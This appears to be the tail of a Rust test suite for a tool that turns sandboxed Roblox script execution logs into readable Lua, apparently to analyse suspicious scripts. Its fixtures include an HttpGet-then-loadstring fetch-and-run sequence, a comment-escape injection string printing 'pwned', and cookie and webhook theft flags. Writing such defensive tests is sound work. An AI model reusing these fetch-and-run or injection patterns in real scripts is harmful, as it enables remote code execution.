    assert!(out.text.contains(":Disconnect()"));
}

#[test]
fn r3_deep_paths_and_deep_spawns() {
    let mut b = B::new("deep.lua");
    let mut v = svc("Workspace");
    for i in 0..300 {
        v = child(&v, &format!("iref:d{i}"), &format!("F{i}"), "Folder", if i % 2 == 0 { SegVia::Index } else { SegVia::WaitForChild { timeout: None } });
    }
    b.ev(1, 1, EventKind::NewIndex { target: v.clone(), key: "Name".into(), value: s("x"), old: None });
    let mut parent = 1;
    for t in 2..302u32 {
        b.thread(t, parent, SpawnHow::TaskSpawn, func(t, None, 2, &[]));
        b.ev(parent, 2, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: t, func: func(t, None, 2, &[]), delay_s: None, args: vec![] });
        b.ev(t, 3, call(builtin("print"), None, vec![n(t as f64)], None));
        parent = t;
    }
    let out = render_ok(&b.log);
    assert!(out.text.contains("nested deeper than 100: shown flat"), "missing flatten note");
    assert!(out.text.contains("print(301)"));
}

// ------------------------------------------------------------- R4, R5, R6

#[test]
fn r4_deterministic() {
    for log in [example_buy_remote(), example_threads(), fuzz_log(7)] {
        let a = render(&log, &opts());
        let b = render(&log, &opts());
        assert_eq!(a.text, b.text);
        assert_eq!(a.line_map, b.line_map);
    }
}

#[test]
fn r5_self_check_fallback() {
    let log = example_buy_remote();
    let target = log.events.iter().find(|e| matches!(e.kind, EventKind::Call { callee: Callee::Executor { ref name, .. }, .. } if name == "writefile")).unwrap().seq;
    INJECT_BAD.with(|c| c.set(Some(target)));
    let out = render(&log, &opts());
    INJECT_BAD.with(|c| c.set(None));
    assert!(out.fallback_used);
    assert!(out.text.contains(&format!("-- rove: could not render (seq {target})")), "{}", out.text);
    compile_ok(&out.text);
    // Everything else is still there.
    assert!(out.text.contains("Buy:FireServer(\"Sword\", 1)"));
    // And the corpus never needs it.
    for log in all_examples() {
        assert!(!render(&log, &opts()).fallback_used);
    }
}

#[test]
#[cfg_attr(debug_assertions, ignore)]
fn r6_hundred_thousand_events_fast() {
    let log = big_log(100_000);
    let t = std::time::Instant::now();
    let out = render(&log, &opts());
    let ms = t.elapsed().as_millis();
    assert!(!out.fallback_used);
    assert!(ms < 200, "{ms} ms");
}

fn big_log(n_events: usize) -> EnvLog {
    let mut b = B::new("big.lua");
    let rs = svc("ReplicatedStorage");
    for i in 0..n_events {
        let r = child(&rs, &format!("iref:r{}", i % 500), &format!("Remote{}", i % 500), "RemoteEvent", SegVia::Index);
        b.ev(1, (i % 300) as i32 + 1, call(method("RemoteEvent", "FireServer"), Some(r), vec![n(i as f64), s("arg")], None));
    }
    b.log
}

#[test]
fn caps_close_open_blocks() {
    let mut b = B::new("cap.lua");
    b.thread(2, 1, SpawnHow::TaskSpawn, func(1, None, 1, &[]));
    b.ev(1, 1, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: 2, func: func(1, None, 1, &[]), delay_s: None, args: vec![] });
    // Squares: no fixed step, so the calls don't fold into a numeric for.
    for i in 0..500 {
        b.ev(2, 2, call(builtin("print"), None, vec![n((i * i) as f64)], None));
    }
    let o = LuaOptions { max_statements: 100, ..opts() };
    let out = render(&b.log, &o);
    compile_ok(&out.text);
    assert!(!out.complete);
    assert!(out.cut_at_seq.is_some());
    assert!(out.text.contains("===== .lua cut: 100 statements"), "{}", out.text);
    let big = big_log(30_000);
    let out = render(&big, &opts());
    compile_ok(&out.text);
    assert!(!out.complete && out.text.contains(".lua cut: 20,000 statements"));
}

#[test]
fn line_map_points_at_statements() {
    let log = example_buy_remote();
    let out = render(&log, &opts());
    let lines: Vec<&str> = out.text.lines().collect();
    let fire = log.events.iter().find(|e| matches!(&e.kind, EventKind::Call { args, .. } if args.first() == Some(&s("Sword")))).unwrap().seq;
    // The statement's line (a binding made for it shares its seq).
    assert!(out.line_map.iter().filter(|(_, sq)| *sq == fire).any(|(l, _)| lines[*l as usize - 1].contains("FireServer(\"Sword\"")));
    // Sorted by line, and the guard counts as line 2.
    assert!(out.line_map.windows(2).all(|w| w[0].0 <= w[1].0));
}

// --------------------------------------------------------- R8 comment safety

#[test]
fn r8_comment_and_string_safety() {
    let evil = "x\nprint('pwned')\r--[[ ]] ]==] \u{202e}\u{2028}\u{0}";
    let mut b = B::new(evil);
    b.log.mode = ModeInfo::Client { place_id: Some(1), place_name: Some(evil.into()), job_prefix: Some(evil.into()), account_display: Some(evil.into()) };
    b.log.state = RunStateKind::Ended { reason: evil.into() };
    let ws = svc("Workspace");
    let p = child(&ws, "iref:evil", evil, evil, SegVia::FindFirstChild);
    let e = b.ev(1, 1, EventKind::NewIndex { target: p.clone(), key: evil.into(), value: s(evil), old: Some(s(evil)) });
    e.note = Some(evil.into());
    e.errored = Some(evil.into());
    b.ev(1, 2, EventKind::Error { message: evil.into(), uncaught: false, traceback_line: None });
    b.ev(1, 3, EventKind::GlobalRead { name: evil.into(), value: s(evil) });
    b.ev(1, 4, call(Callee::Executor { name: evil.into(), alias: None }, None, vec![s(evil), Value::Enum { path: format!("Enum.{evil}.x") }], Some(vec![s(evil)])));
    b.ev(1, 5, call(Callee::Method { class: evil.into(), method: evil.into(), through_hook: false }, Some(p.clone()), vec![], None));
    b.ev(1, 6, EventKind::Index { target: p.clone(), key: evil.into(), value: s(evil) });
    b.ev(1, 7, EventKind::EnvWrite { table: EnvTable::G, key: s(evil), value: table(9, vec![], vec![(evil, s(evil))]) });
    b.flag(Flag::Cookie, 1, evil);
    b.log.counters.quiet.push((evil.into(), 1));
    let out = render_ok(&b.log);
    for line in out.text.lines() {
        let t = line.trim_start();
        assert!(!t.starts_with("print('pwned')"), "escaped a comment: {line}");
        assert!(!line.contains('\u{202e}') && !line.contains('\u{2028}') && !line.contains('\0'), "raw control: {line:?}");
    }
}

// ------------------------------------------------------------------ R9 repeat

#[test]
fn r9_repeat_and_sentinels() {
    let mut b = B::new("repeat.lua");
    let rs = svc("ReplicatedStorage");
    let r = child(&rs, "iref:r", "R", "RemoteEvent", SegVia::Index);
    b.ev(1, 2, EventKind::Repeat { site: Site { chunk: 0, line: 2, pc: 1 }, of: Box::new(call(method("RemoteEvent", "FireServer"), Some(r.clone()), vec![n(1.0)], None)), n: 37, first_seq: 1, last_seq: 40, first: None, varied: false });
    b.ev(1, 3, EventKind::Repeat { site: Site { chunk: 0, line: 3, pc: 1 }, of: Box::new(call(method("RemoteEvent", "FireServer"), Some(r.clone()), vec![table(3, vec![], vec![])], None)), n: 12, first_seq: 1, last_seq: 40, first: None, varied: false });
    b.ev(1, 4, EventKind::Repeat { site: Site { chunk: 0, line: 4, pc: 1 }, of: Box::new(EventKind::GlobalRead { name: "myFlag".into(), value: Value::Nil }), n: 9, first_seq: 1, last_seq: 40, first: None, varied: false });
    b.ev(1, 5, call(builtin("print"), None, vec![Value::Budget, Value::Unpinned { ty: "table".into() }, Value::Code { size: 2048, sha256: "aa".into(), origin: CodeOrigin::Built }, Value::Body { size: 5, sha256: "bb".into(), url: None, text: None }], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("for _ = 1, 37 do R_2:FireServer(1) end") || t.contains("for _ = 1, 37 do game:GetService(\"ReplicatedStorage\").R:FireServer(1) end"), "{t}");
    assert!(t.contains("x12 (args varied; last shown)"), "{t}");
    assert!(t.contains("myFlag") && t.contains("x9"), "{t}");
    assert!(t.contains("\"<rove:more>\"") && t.contains("\"<rove:table>\"") && t.contains("\"<rove:body 5 B sha256:bb>\""), "{t}");
    assert!(t.contains("<rove:code 2.0 KB sha256:aa from a string built at run time>"), "{t}");
}

#[test]
fn empty_and_minimal_logs_compile() {
    let b = B::new("empty.lua");
    let out = render_ok(&b.log);
    assert!(out.text.starts_with("-- Rove env log: empty.lua, sandbox"));
    let mut b = B::new("orphans.lua");
    b.ev(9, 1, call(builtin("print"), None, vec![s("from a thread nobody spawned")], None));
    let out = render_ok(&b.log);
    assert!(out.text.contains("started where the log could not see"), "{}", out.text);
}

pub fn all_examples() -> Vec<EnvLog> {
    vec![example_buy_remote(), example_cookie_logger(), example_hooks(), example_threads(), example_persistence(), example_spam_cut()]
}

// -------------------------------------------------------------------- fuzz

struct Rng(u64);
impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    fn below(&mut self, n: u64) -> u64 {
        if n == 0 { 0 } else { self.next() % n }
    }
    fn pick<'a, T>(&mut self, xs: &'a [T]) -> &'a T {
        &xs[self.below(xs.len() as u64) as usize]
    }
}

const NASTY: &[&str] = &["", "a", "end", "game", "R", "]]", "--[[", "x\ny", "\r", "\u{202e}", "a b", "1x", "_", "Players", "ok", "]=]", "\0", "🙂", "local", "\\", "\""];

fn rstr(r: &mut Rng) -> String {
    let k = r.below(3) + 1;
    (0..k).map(|_| r.pick(NASTY).to_string()).collect::<Vec<_>>().join("")
}

fn rval(r: &mut Rng, depth: u32, tids: u32) -> Value {
    match r.below(if depth > 2 { 9 } else { 15 }) {
        0 => Value::Nil,
        1 => Value::Bool { v: r.below(2) == 0 },
        2 => n(*r.pick(&[0.0, -0.0, 1.5, f64::NAN, f64::INFINITY, -1e300, 42.0])),
        3 | 4 => {
            let s0 = rstr(r);
            Value::Str { len: s0.len() as u64 + r.below(3) * 1000, cut: r.below(4) == 0, sha256: Some("ab".into()), taint: if r.below(5) == 0 { Some(Taint::Body { url: rstr(r) }) } else { None }, redacted: None, bin: r.below(8) == 0, s: s0 }
        }
        5 => rinst(r),
        6 => Value::Enum { path: format!("Enum.{}.{}", rstr(r), rstr(r)) },
        7 => Value::Dt { ty: r.pick(&["Vector3", "CFrame", "Color3", "UDim2", "TweenInfo", "Faces", "Font", "PathWaypoint", "RaycastParams", "NumberSequence"]).to_string(), nums: (0..r.below(13)).map(|i| i as f64 * 0.5).collect(), text: if r.below(2) == 0 { Some(rstr(r)) } else { None }, parts: vec![s("FilterType"), n(1.0)] },
        8 => *Box::new(match r.below(6) {
            0 => Value::Budget,
            1 => Value::Unpinned { ty: rstr(r) },
            2 => Value::Code { size: r.below(100_000), sha256: "cc".into(), origin: CodeOrigin::Http { url: rstr(r) } },
            3 => Value::Body { size: r.below(100), sha256: "ab".into(), url: Some(rstr(r)), text: None },
            4 => Value::Buffer { len: 3, sha256: "dd".into(), head: None },
            _ => Value::Ref { vid: r.below(20) as u32 },
        }),
        9 | 10 => {
            let arr = (0..r.below(4)).map(|_| rval(r, depth + 1, tids)).collect();
            let hash = (0..r.below(4)).map(|_| (if r.below(2) == 0 { s(&rstr(r)) } else { rval(r, depth + 1, tids) }, rval(r, depth + 1, tids))).collect();
            Value::Table { vid: r.below(30) as u32, array: arr, hash, more: r.below(3) as u32, depth_cut: r.below(5) == 0, mt: if r.below(6) == 0 { Some(Box::new(table(99, vec![], vec![]))) } else { None } }
        }
        11 => Value::Func { vid: 100 + r.below(20) as u32, kind: r.pick(&[FuncKind::Script, FuncKind::C, FuncKind::Executor, FuncKind::LoadedChunk { chunk: 1 }]).clone(), name: if r.below(2) == 0 { Some(rstr(r)) } else { None }, line: r.below(50) as i32, params: (0..r.below(3)).map(|_| rstr(r)).collect(), vararg: r.below(2) == 0 },
        12 => Value::Conn { vid: 200 + r.below(10) as u32 },
        13 => Value::Thread { tid: Some(r.below(tids as u64) as u32 + 1), vid: 300 + r.below(10) as u32 },
        _ => Value::Signal { owner: Box::new(rinst(r)), event: rstr(r) },
    }
}

fn rinst(r: &mut Rng) -> Value {
    let depth = r.below(5);
    let mut v = if r.below(10) == 0 { inst("iref:game", "DataModel", vec![]) } else { svc(*r.pick(&["Workspace", "Players", "ReplicatedStorage", "end", "a b"])) };
    for _ in 0..depth {
        let via = match r.below(7) {
            0 => SegVia::Index,
            1 => SegVia::FindFirstChild,
            2 => SegVia::WaitForChild { timeout: Some(5.0) },
            3 => SegVia::OfClass,
            4 => SegVia::Ancestor,
            5 => SegVia::ChildIndex { i: 2, of_n: 3 },
            _ => SegVia::NilParent,
        };
        if matches!(v, Value::Instance { ref path, .. } if path.is_empty()) {
            break;
        }
        let nm = rstr(r);
        let id = format!("iref:{}", r.below(25));
        v = child(&v, &id, &nm, &rstr(r), via);
    }
    if r.below(12) == 0 {
        if let Value::Instance { path, created_by_run, .. } = &mut v {
            path.clear();
            *created_by_run = true;
        }
    }
    v
}

fn rcallee(r: &mut Rng) -> Callee {
    match r.below(7) {
        0 => Callee::Executor { name: r.pick(&["request", "writefile", "loadstring", "getgenv", "task.spawn", "hookfunction", "syn.request", "weird name"]).to_string(), alias: if r.below(3) == 0 { Some(rstr(r)) } else { None } },
        1 => Callee::Builtin { name: r.pick(&["print", "task.spawn", "coroutine.create", "rawset", "?"]).to_string() },
        2 | 3 => Callee::Method { class: rstr(r), method: r.pick(&["FireServer", "GetService", "WaitForChild", "Connect", "end", "a b", "Kick"]).to_string(), through_hook: r.below(4) == 0 },
        4 => Callee::GameFunc { name: Some(rstr(r)), script: Some(rstr(r)), line: 3 },
        5 => Callee::ScriptFunc { vid: 100 + r.below(20) as u32, name: Some(rstr(r)), line: 1 },
        _ => Callee::Unknown { vid: 100 + r.below(20) as u32 },
    }
}

fn rkind(r: &mut Rng, tids: u32, depth: u32) -> EventKind {
    let tids_v = |r: &mut Rng| r.below(tids as u64) as u32 + 1;
    match r.below(18) {
        0 => EventKind::GlobalRead { name: rstr(r), value: rval(r, 0, tids) },
        1 => EventKind::ImportRead { path: vec![rstr(r), rstr(r)], value: rval(r, 0, tids) },
        2 => EventKind::GlobalWrite { name: rstr(r), value: rval(r, 0, tids) },
        3 => EventKind::EnvRead { table: EnvTable::Genv, key: rval(r, 1, tids), value: rval(r, 0, tids) },
        4 => EventKind::EnvWrite { table: r.pick(&[EnvTable::Genv, EnvTable::G, EnvTable::Shared, EnvTable::Metatable { of: Box::new(svc("Players")) }]).clone(), key: rval(r, 1, tids), value: rval(r, 0, tids) },
        5 => EventKind::Iterate { table: EnvTable::Renv, entries: 3 },
        6 => EventKind::Index { target: rval(r, 0, tids), key: rstr(r), value: rval(r, 0, tids) },
        7 => EventKind::NewIndex { target: rval(r, 0, tids), key: rstr(r), value: rval(r, 0, tids), old: if r.below(2) == 0 { Some(rval(r, 1, tids)) } else { None } },
        8 | 9 | 10 => EventKind::Call {
            callee: rcallee(r),
            self_: if r.below(2) == 0 { Some(rval(r, 0, tids)) } else { None },
            args: (0..r.below(5)).map(|_| rval(r, 0, tids)).collect(),
            ret: if r.below(2) == 0 { Some((0..r.below(3)).map(|_| rval(r, 0, tids)).collect()) } else { None },
            api: None,
        },
        11 => EventKind::Spawn { how: *r.pick(&[SpawnHow::TaskSpawn, SpawnHow::TaskDefer, SpawnHow::TaskDelay, SpawnHow::Spawn, SpawnHow::Delay, SpawnHow::CoroutineCreate, SpawnHow::CoroutineWrap, SpawnHow::Actor, SpawnHow::Callback]), child: tids_v(r), func: rval(r, 2, tids), delay_s: Some(1.0), args: vec![rval(r, 1, tids)] },
        12 => EventKind::Connect { signal: rval(r, 1, tids), how: r.pick(&[ConnectHow::Connect, ConnectHow::Once, ConnectHow::ConnectParallel, ConnectHow::Callback { member: "OnClientInvoke".into() }]).clone(), func: rval(r, 2, tids), conn: Value::Conn { vid: 200 + r.below(10) as u32 } },
        13 => EventKind::Resume { child: tids_v(r), args: vec![rval(r, 1, tids)] },
        14 => EventKind::Yield { values: vec![rval(r, 1, tids)] },
        15 => EventKind::Load { chunk: 1, origin: CodeOrigin::Decoded { from: Box::new(CodeOrigin::Built) }, size: 10, sha256: "ee".into(), ok: r.below(2) == 0, error: Some(rstr(r)) },
        16 => match r.below(3) {
            0 => EventKind::Error { message: rstr(r), uncaught: true, traceback_line: Some(1) },
            1 => EventKind::ThreadEnd { result: ThreadResult::Errored { message: rstr(r) } },
            _ => EventKind::HookRun { hook: 1, method: Some(rstr(r)), from_game: 1, from_script: 2, passed_through: 3 },
        },
        _ if depth < 2 => EventKind::Repeat { site: Site { chunk: 0, line: 1, pc: 1 }, of: Box::new(rkind(r, tids, depth + 1)), n: r.below(100) + 2, first_seq: 1, last_seq: 9, first: None, varied: false },
        _ => EventKind::Yield { values: vec![] },
    }
}

pub fn fuzz_log(seed: u64) -> EnvLog {
    let mut r = Rng(seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1);
    let mut b = B::new(&rstr(&mut r));
    let tids = r.below(8) as u32 + 1;
    for t in 2..=tids {
        let how = *r.pick(&[SpawnHow::TaskSpawn, SpawnHow::Callback, SpawnHow::CoroutineCreate, SpawnHow::CoroutineWrap, SpawnHow::TaskDelay]);
        let parent = r.below(t as u64 - 1) as u32 + 1;
        b.thread(t, parent, how, rval(&mut r, 2, tids));
    }
    let count = r.below(60);
    for _ in 0..count {
        let tid = r.below(tids as u64) as u32 + 1;
        let line = r.below(40) as i32;
        let k = rkind(&mut r, tids, 0);
        let e = b.ev(tid, line, k);
        if r.below(4) == 0 {
            e.flags = vec![*r.pick(&[Flag::Cookie, Flag::Webhook, Flag::Http, Flag::Error, Flag::RemoteSpam])];
        }
        if r.below(6) == 0 {
            e.note = Some(rstr(&mut r));
        }
        if r.below(8) == 0 {
            e.errored = Some(rstr(&mut r));
        }
        e.caller.chunk = r.below(3) as u32;
    }
    if r.below(4) == 0 {
        b.log.cut = Some(CutInfo { at_seq: 9, at_t_us: 1, reason: rstr(&mut r), kept: 8, total: 99, top_after: vec![(rstr(&mut r), 3)] });
        for _ in 0..r.below(5) {
            let k = rkind(&mut r, tids, 0);
            let e = b.ev(1, 1, k).clone();
            b.log.events.pop();
            b.log.flagged_after_cut.push(e);
        }
    }
    b.log
}

#[test]
fn c2_fuzz_random_streams_always_compile() {
    let n: u64 = std::env::var("ENVLOG_FUZZ").ok().and_then(|v| v.parse().ok()).unwrap_or(2000);
    for seed in 0..n {
        let log = fuzz_log(seed);
        let out = std::panic::catch_unwind(|| render(&log, &opts())).unwrap_or_else(|_| panic!("panic on seed {seed}"));
        if let Err((_, msg)) = check::compile(&out.text) {
            panic!("seed {seed} does not compile: {msg}\n{}", out.text);
        }
        assert!(!out.fallback_used, "seed {seed} needed the fallback:\n{}", render_raw_for_debug(&log));
        let small = LuaOptions { max_statements: 7, reads: ReadsMode::All, guard: seed % 2 == 0, ..opts() };
        let out = render(&log, &small);
        compile_ok(&out.text);
    }
}

/// The output with the self-check bypassed, to show what failed.
fn render_raw_for_debug(log: &EnvLog) -> String {
    let an = analyze::analyze(log, &[]);
    let (out, _, _) = super::render_pass_for_tests(log, &opts(), &an);
    match check::compile(&out.text) {
        Ok(()) => out.text,
        Err((l, m)) => format!("{m} at {l:?}\n{}", out.text),
    }
}


/// Structured random logs: spawn trees with their Call partners, handlers
/// with several runs, coroutines resumed and yielded, loaded chunks, values
/// shared between threads, deep nesting.
pub fn fuzz_structured(seed: u64) -> EnvLog {
    let mut r = Rng(seed.wrapping_mul(0xD1B5_4A32_D192_ED03) | 1);
    let mut b = B::new("structured.lua");
    let mut next_tid = 2u32;
    let mut live: Vec<u32> = vec![1];
    let shared: Vec<Value> = (0..6).map(|_| rval(&mut r, 0, 4)).collect();
    let steps = r.below(120) + 1;
    for _ in 0..steps {
        let tid = *r.pick(&live);
        let line = r.below(60) as i32 + 1;
        match r.below(9) {
            0 | 1 => {
                // Call + Spawn, adjacent, same line.
                let how = *r.pick(&[SpawnHow::TaskSpawn, SpawnHow::TaskDefer, SpawnHow::TaskDelay, SpawnHow::CoroutineCreate, SpawnHow::CoroutineWrap, SpawnHow::Spawn]);
                let child = next_tid;
                next_tid += 1;
                let f = func(1000 + child, if r.below(2) == 0 { Some("worker") } else { None }, line, &["a", "b"]);
                b.thread(child, tid, how, f.clone());
                let name = match how {
                    SpawnHow::TaskSpawn => "task.spawn",
                    SpawnHow::TaskDefer => "task.defer",
                    SpawnHow::TaskDelay => "task.delay",
                    SpawnHow::CoroutineCreate => "coroutine.create",
                    SpawnHow::CoroutineWrap => "coroutine.wrap",
                    _ => "spawn",
                };
                let ret = match how {
                    SpawnHow::CoroutineWrap => Value::Func { vid: 2000 + child, kind: FuncKind::C, name: None, line: -1, params: vec![], vararg: true },
                    _ => Value::Thread { tid: Some(child), vid: 3000 + child },
                };
                if r.below(2) == 0 {
                    b.ev(tid, line, call(builtin(name), None, vec![f.clone()], Some(vec![ret])));
                    b.ev(tid, line, EventKind::Spawn { how, child, func: f, delay_s: Some(0.5), args: vec![] });
                } else {
                    b.ev(tid, line, EventKind::Spawn { how, child, func: f, delay_s: None, args: vec![shared[0].clone()] });
                    b.ev(tid, line, call(builtin(name), None, vec![], Some(vec![ret])));
                }
                live.push(child);
            }
            2 => {
                // A handler with several runs.
                let vid = 5000 + r.below(4) as u32;
                let f = func(vid, Some("onEvent"), line, &["x"]);
                let sig = Value::Signal { owner: Box::new(svc("RunService")), event: "Heartbeat".into() };
                let conn = Value::Conn { vid: 6000 + vid };
                b.ev(tid, line, call(method("RBXScriptSignal", "Connect"), Some(sig.clone()), vec![f.clone()], Some(vec![conn.clone()])));
                b.ev(tid, line, EventKind::Connect { signal: sig, how: ConnectHow::Connect, func: f.clone(), conn });
                for _ in 0..r.below(4) {
                    let child = next_tid;
                    next_tid += 1;
                    b.thread(child, tid, SpawnHow::Callback, f.clone());
                    live.push(child);
                }
            }
            3 => {
                let child = *r.pick(&live);
                b.ev(tid, line, EventKind::Resume { child, args: vec![shared[1].clone()] });
            }
            4 => {
                b.ev(tid, line, EventKind::Yield { values: vec![shared[2].clone()] });
            }
            5 => {
                // loadstring + Load + call of the chunk.
                let sha = format!("{:x}", r.below(4));
                let code = Value::Code { size: 1234, sha256: sha.clone(), origin: CodeOrigin::Http { url: "https://x".into() } };
                let f = Value::Func { vid: 7000 + r.below(3) as u32, kind: FuncKind::LoadedChunk { chunk: 1 }, name: None, line: 0, params: vec![], vararg: true };
                b.ev(tid, line, call(method("DataModel", "HttpGet"), Some(inst("iref:game", "DataModel", vec![])), vec![s("https://x")], Some(vec![Value::Body { size: 1234, sha256: sha.clone(), url: None, text: None }])));
                b.ev(tid, line, call(exec("loadstring"), None, vec![code], Some(vec![f.clone()])));
                b.ev(tid, line, EventKind::Load { chunk: 1, origin: CodeOrigin::Http { url: "https://x".into() }, size: 1234, sha256: sha, ok: true, error: None });
                if let Value::Func { vid, .. } = f {
                    b.ev(tid, line, call(Callee::Unknown { vid }, None, vec![], None));
                }
            }
            6 => {
                let k = rkind(&mut r, next_tid, 0);
                b.ev(tid, line, k);
            }
            _ => {
                let v = r.pick(&shared).clone();
                let w = r.pick(&shared).clone();
                b.ev(tid, line, call(method("RemoteEvent", "FireServer"), Some(v), vec![w], None));
            }
        }
    }
    b.log
}

#[test]
fn c2_fuzz_structured_always_compile() {
    let n: u64 = std::env::var("ENVLOG_FUZZ").ok().and_then(|v| v.parse().ok()).unwrap_or(2000);
    for seed in 0..n {
        let log = fuzz_structured(seed);
        let out = std::panic::catch_unwind(|| render(&log, &opts())).unwrap_or_else(|_| panic!("panic on seed {seed}"));
        assert!(!out.fallback_used, "seed {seed} needed the fallback:\n{}", render_raw_for_debug(&log));
        compile_ok(&out.text);
        let small = LuaOptions { max_statements: 1 + (seed as usize % 13), ..opts() };
        compile_ok(&render(&log, &small).text);
    }
}


#[test]
fn a_script_global_named_r_does_not_clash() {
    let mut b = B::new("r.lua");
    b.ev(1, 1, EventKind::GlobalWrite { name: "R".into(), value: n(5.0) });
    b.ev(1, 2, call(Callee::Executor { name: "R.go".into(), alias: None }, None, vec![], None));
    b.ev(1, 3, call(Callee::GameFunc { name: Some("Notify".into()), script: None, line: 1 }, None, vec![], None));
    let out = render_ok(&b.log);
    assert!(out.text.contains("getfenv()[\"R\"] = 5"), "{}", out.text);
    assert!(out.text.contains("getgenv()[\"R.go\"]()"), "{}", out.text);
    // A game function the log has no value for: a stub defined where it is
    // first called, never an R field nothing sets.
    assert!(out.text.contains("local Notify = function(...) --[[ game function Notify ]] end") && out.text.contains("\nNotify()"), "{}", out.text);
}

// ------------------------------------------------ readability (30 Dec 2026)

fn game_v() -> Value {
    inst("iref:game", "DataModel", vec![])
}

fn cfunc(vid: Vid, name: &str) -> Value {
    Value::Func { vid, kind: FuncKind::C, name: Some(name.into()), line: -1, params: vec![], vararg: false }
}

/// Item 8: a method called through its function value (`gs(game, "Players")`,
/// what an obfuscator's VM does for every call) is written as a method call.
#[test]
fn method_called_through_its_value_reads_as_a_method_call() {
    let mut b = B::new("methods.lua");
    let players = svc("Players");
    b.ev(1, 2, call(builtin("GetService"), None, vec![game_v(), s("Players")], Some(vec![players.clone()])));
    b.ev(1, 4, call(builtin("FindFirstChild"), None, vec![svc("Workspace"), s("Nope")], Some(vec![Value::Nil])));
    b.ev(1, 6, call(builtin("pcall"), None, vec![cfunc(9, "GetService"), game_v(), s("Lighting")], Some(vec![Value::Bool { v: true }])));
    b.ev(1, 7, call(builtin("xpcall"), None, vec![cfunc(9, "GetService"), Value::Func { vid: 10, kind: FuncKind::Builtin, name: Some("warn".into()), line: -1, params: vec![], vararg: false }, game_v(), s("Nope")], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("game:GetService(\"Players\")"), "{t}");
    assert!(t.contains("game:GetService(\"Workspace\"):FindFirstChild(\"Nope\")"), "{t}");
    assert!(t.contains("pcall(game.GetService, game, \"Lighting\")"), "{t}");
    assert!(t.contains("xpcall(game.GetService, warn, game, \"Nope\")"), "{t}");
    assert!(!t.contains("C function"), "{t}");
}

fn set_attr(part: &Value, v: f64) -> EventKind {
    call(method("Part", "SetAttribute"), Some(part.clone()), vec![s("Step"), n(v)], None)
}

/// Item 9: a counted loop past the site budget (a Repeat that knows its first
/// and last turns) continues the loop of the turns before it.
#[test]
fn counted_loop_over_the_site_budget_is_one_loop() {
    let mut b = B::new("loops.lua");
    let part = inst("iref:p", "Part", vec![seg("Part", SegVia::NilParent, "Part")]);
    for i in 1..=256 {
        b.ev(1, 2, set_attr(&part, i as f64));
    }
    b.ev(1, 2, EventKind::Repeat { site: Site { chunk: 0, line: 2, pc: 1 }, of: Box::new(set_attr(&part, 300.0)), n: 44, first_seq: 0, last_seq: 0, first: Some(Box::new(set_attr(&part, 257.0))), varied: false });
    b.ev(1, 3, call(builtin("print"), None, vec![s("after")], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("for i = 1, 300 do "), "{t}");
    assert!(t.contains(":SetAttribute(\"Step\", i) end -- x300, L2"), "{t}");
    assert!(!t.contains("257"), "{t}");
    let lp = t.find("for i = 1, 300").unwrap();
    assert!(t.find("print(\"after\")").unwrap() > lp, "{t}");
}

/// Item 9: waits that differ by a few ms still fold; a loop body of a few
/// statements folds as a whole; the digits in a string count too.
#[test]
fn loops_fold_through_wait_jitter_and_multi_statement_bodies() {
    let mut b = B::new("loops2.lua");
    let part = inst("iref:p", "Part", vec![seg("Part", SegVia::NilParent, "Part")]);
    for (i, w) in [14u64, 16, 19, 15, 16].iter().enumerate() {
        b.ev(1, 2, call(builtin("task.wait"), None, vec![n(0.01)], Some(vec![n(0.016)]))).waited_us = Some(w * 1000 + i as u64);
    }
    for i in 1..=40 {
        b.ev(1, 3, EventKind::NewIndex { target: part.clone(), key: "Name".into(), value: s(&format!("P{i}")), old: None });
        b.ev(1, 3, call(builtin("task.wait"), None, vec![n(0.01)], None)).waited_us = Some(14_000 + (i % 5) * 1000);
    }
    for i in 1..=3 {
        b.ev(1, 4, call(builtin("print"), None, vec![s("tick"), n(i as f64)], None));
    }
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("for _ = 1, 5 do task.wait(0.01) end -- x5, L2 --> 0.016; waited 14-19 ms"), "{t}");
    assert!(t.contains("for i = 1, 40 do -- x40\n"), "{t}");
    assert!(t.contains(".Name = \"P\" .. i -- L3 Part\n"), "{t}");
    assert!(t.contains("\ttask.wait(0.01) -- L3 waited 14-18 ms\nend"), "{t}");
    assert!(t.contains("for i = 1, 3 do print(\"tick\", i) end -- x3, L4"), "{t}");
}

/// Two turns of a longer body stay as they are; a loop that stops half way
/// shows the half turn after it.
#[test]
fn short_and_broken_multi_statement_runs_stay_exact() {
    let mut b = B::new("loops3.lua");
    for _ in 0..2 {
        b.ev(1, 1, call(builtin("print"), None, vec![s("a")], None));
        b.ev(1, 1, call(builtin("warn"), None, vec![s("b")], None));
    }
    b.ev(1, 2, call(builtin("print"), None, vec![s("x")], None));
    for _ in 0..3 {
        b.ev(1, 3, call(builtin("print"), None, vec![s("c")], None));
        b.ev(1, 3, call(builtin("warn"), None, vec![s("d")], None));
    }
    b.ev(1, 3, call(builtin("print"), None, vec![s("c")], None));
    b.ev(1, 4, call(builtin("print"), None, vec![s("end")], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert_eq!(t.matches("print(\"a\") -- L1").count(), 2, "{t}");
    assert!(t.contains("for _ = 1, 3 do -- x3\n\tprint(\"c\") -- L3\n\twarn(\"d\") -- L3\nend\nprint(\"c\") -- L3\nprint(\"end\")"), "{t}");
}

/// Item 10: what a pcall'd function did in the functions it called, and in a
/// metamethod it set off, shows inside the pcall: replaying the log keeps
/// the error caught.
#[test]
fn errors_stay_inside_their_pcall() {
    let mut b = B::new("pcalls.lua");
    let mid = func(20, Some("mid"), 2, &[]);
    b.ev(1, 3, call(builtin("pcall"), None, vec![mid.clone()], Some(vec![Value::Bool { v: false }, s("LocalScript:1: deep")])));
    let inner_part = inst("iref:p", "Part", vec![seg("Part", SegVia::NilParent, "Part")]);
    let e = b.ev(1, 1, call(builtin("Instance.new"), None, vec![s("Part")], Some(vec![inner_part.clone()])));
    e.caller.closure = Some(21);
    e.caller.within = Some(20);
    let e = b.ev(1, 1, call(builtin("error"), None, vec![s("deep")], None));
    e.caller.closure = Some(21);
    e.caller.within = Some(20);
